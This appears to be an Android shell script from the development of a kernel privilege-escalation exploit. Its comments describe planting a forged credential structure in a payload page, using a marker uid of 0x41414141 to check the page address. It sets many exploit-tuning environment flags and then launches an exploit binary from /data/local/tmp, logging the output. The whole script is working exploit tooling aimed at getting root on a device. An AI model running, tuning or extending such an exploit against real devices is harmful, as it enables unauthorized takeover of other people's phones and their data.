#!/system/bin/sh
# Decisive test: user_ns = init_user_ns (a real namespace, so getuid() cannot
# fault on it) and uid = 0x41414141.  If the victim reports uid 0x41414141, the
# cred pointer really lands in our payload page and the only thing left is the
# real uid value; if it reports anything else, the page address is wrong.
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_CRED_FAKE=78
export GLK_FAKE_GID=2000
export GLK_CRED_PAGE_OFF=${CO:-1080}
export GLK_CRED_NS_INIT=1
export GLK_CRED_UID=41414141
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_NO_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 300 ./glkMR --load-prebuilt-profile ./profile.bin > /data/local/tmp/l5_r109.log 2>&1
sync
